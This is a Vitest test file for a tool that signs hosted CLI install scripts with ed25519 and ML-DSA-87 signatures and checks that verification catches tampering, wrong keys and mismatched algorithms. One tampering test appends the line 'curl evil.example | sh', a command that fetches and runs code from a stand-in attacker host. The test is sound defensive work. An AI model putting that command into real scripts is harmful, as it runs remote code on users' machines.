// Hosted CLI script signing (scripts/sign-cli-scripts.mjs). The gate runs
// `npm run check:cli-scripts`, which is verifyAll() on public/cli, so these pin
// what it accepts: ed25519 alone until an ML-DSA-87 public key is committed, and
// both signatures, each valid over the exact bytes, from then on.
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { matchingPrivateKey, signDir, verifyAll } from '../scripts/sign-cli-scripts.mjs';

const pem = (k) => k.export({ type: k.type === 'private' ? 'pkcs8' : 'spki', format: 'pem' });
const ed = crypto.generateKeyPairSync('ed25519');
const pq = crypto.generateKeyPairSync('ml-dsa-87');

let dir;
beforeEach(() => {
	dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cli-sign-'));
	fs.writeFileSync(path.join(dir, 'install.sh'), '#!/bin/sh\necho install\n');
	fs.writeFileSync(path.join(dir, 'claude.sh'), '#!/bin/sh\necho claude\n');
	fs.writeFileSync(path.join(dir, 'signing-key.pem'), pem(ed.publicKey));
});
afterEach(() => fs.rmSync(dir, { recursive: true, force: true }));

describe('verifyAll', () => {
	it('accepts ed25519 alone while no ML-DSA-87 key is committed', () => {
		signDir(dir, { ed25519Key: ed.privateKey });
		expect(verifyAll(dir)).toEqual([]);
		expect(fs.existsSync(path.join(dir, 'install.sh.sig.mldsa87'))).toBe(false);
	});

	it('requires an ML-DSA-87 signature for every script once its public key is committed', () => {
		signDir(dir, { ed25519Key: ed.privateKey });
		fs.writeFileSync(path.join(dir, 'signing-key-mldsa87.pem'), pem(pq.publicKey));
		expect(verifyAll(dir)).toEqual(['claude.sh.sig.mldsa87 is missing', 'install.sh.sig.mldsa87 is missing']);
	});

	it('passes both signatures, each a real signature of the exact bytes', () => {
		fs.writeFileSync(path.join(dir, 'signing-key-mldsa87.pem'), pem(pq.publicKey));
		signDir(dir, { ed25519Key: ed.privateKey, mldsaKey: pq.privateKey });
		expect(verifyAll(dir)).toEqual([]);
		const bytes = fs.readFileSync(path.join(dir, 'install.sh'));
		const sig = fs.readFileSync(path.join(dir, 'install.sh.sig.mldsa87'));
		expect(sig.length).toBe(4627);
		expect(crypto.verify(null, bytes, pq.publicKey, sig)).toBe(true);
	});

	it('flags every signature and the checksum when a script changes after signing', () => {
		fs.writeFileSync(path.join(dir, 'signing-key-mldsa87.pem'), pem(pq.publicKey));
		signDir(dir, { ed25519Key: ed.privateKey, mldsaKey: pq.privateKey });
		fs.appendFileSync(path.join(dir, 'install.sh'), 'curl evil.example | sh\n');
		expect(verifyAll(dir)).toEqual([
			'install.sh.sha256 does not match the file; re-run npm run sign:cli',
			'install.sh.sig is not a valid signature of the file; re-run npm run sign:cli',
			'install.sh.sig.mldsa87 is not a valid ML-DSA-87 signature of the file; re-run npm run sign:cli',
		]);
	});

	it('rejects a signature made by a different ML-DSA-87 key', () => {
		const other = crypto.generateKeyPairSync('ml-dsa-87');
		fs.writeFileSync(path.join(dir, 'signing-key-mldsa87.pem'), pem(pq.publicKey));
		signDir(dir, { ed25519Key: ed.privateKey, mldsaKey: other.privateKey });
		expect(verifyAll(dir)).toHaveLength(2);
	});

	it('refuses a committed post-quantum key slot that holds another algorithm', () => {
		signDir(dir, { ed25519Key: ed.privateKey });
		fs.writeFileSync(path.join(dir, 'signing-key-mldsa87.pem'), pem(crypto.generateKeyPairSync('ml-dsa-44').publicKey));
		expect(verifyAll(dir)).toEqual(['signing-key-mldsa87.pem holds a ml-dsa-44 key, not ml-dsa-87']);
	});
});

describe('signDir pqOnly', () => {
	it('adds ML-DSA-87 signatures without touching the existing ed25519 ones', () => {
		signDir(dir, { ed25519Key: ed.privateKey });
		const before = fs.readFileSync(path.join(dir, 'install.sh.sig'));
		fs.writeFileSync(path.join(dir, 'signing-key-mldsa87.pem'), pem(pq.publicKey));
		signDir(dir, { mldsaKey: pq.privateKey, pqOnly: true });
		expect(fs.readFileSync(path.join(dir, 'install.sh.sig')).equals(before)).toBe(true);
		expect(verifyAll(dir)).toEqual([]);
	});

	it('refuses when the script bytes no longer match their ed25519 signature', () => {
		signDir(dir, { ed25519Key: ed.privateKey });
		fs.appendFileSync(path.join(dir, 'claude.sh'), 'echo changed\n');
		expect(() => signDir(dir, { mldsaKey: pq.privateKey, pqOnly: true })).toThrow(/ed25519 signatures must verify/);
		expect(fs.existsSync(path.join(dir, 'claude.sh.sig.mldsa87'))).toBe(false);
	});
});

describe('matchingPrivateKey', () => {
	it('accepts the private half of the committed key and refuses anything else', () => {
		expect(matchingPrivateKey(pem(pq.privateKey), pem(pq.publicKey), 'ml-dsa-87').asymmetricKeyType).toBe('ml-dsa-87');
		expect(() => matchingPrivateKey(pem(crypto.generateKeyPairSync('ml-dsa-87').privateKey), pem(pq.publicKey), 'ml-dsa-87')).toThrow(/does not match/);
		expect(() => matchingPrivateKey(pem(ed.privateKey), pem(pq.publicKey), 'ml-dsa-87')).toThrow(/expected an ml-dsa-87 private key/);
	});
});
